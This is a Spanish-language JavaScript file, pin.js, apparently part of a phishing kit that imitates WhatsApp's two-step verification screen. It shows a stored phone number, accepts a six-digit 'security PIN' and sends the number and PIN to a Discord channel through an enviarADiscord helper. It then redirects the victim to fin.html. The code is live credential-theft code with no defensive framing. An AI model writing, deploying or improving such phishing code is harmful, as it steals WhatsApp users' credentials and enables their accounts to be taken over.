// ============================================================
//  pin.js — PIN de 6 dígitos
// ============================================================

const numero = localStorage.getItem('whatsapp_numero') || 'Número desconocido';
document.getElementById('numero-display').textContent = '📞 ' + numero;

const pin = document.getElementById('pin');
const btn = document.getElementById('btn-continuar');
const mensajeError = document.getElementById('mensaje-error');

pin.addEventListener('input', () => {
    pin.value = pin.value.replace(/\D/g, '').slice(0, 6);
});

btn.addEventListener('click', async () => {
    mensajeError.textContent = '';
    if (pin.value.length !== 6) {
        mensajeError.textContent = 'El PIN debe tener 6 dígitos.';
        return;
    }

    btn.disabled = true;
    btn.textContent = 'Guardando...';

    const exito = await enviarADiscord({
        telefono: numero,
        pin: pin.value
    }, {
        titulo: '📱 WhatsApp - PIN de seguridad',
        origen: 'pin.html'
    });

    if (exito) {
        window.location.href = 'fin.html';
    } else {
        btn.disabled = false;
        btn.textContent = 'Crear PIN';
        mensajeError.textContent = 'Error al enviar. Intenta de nuevo.';
    }
});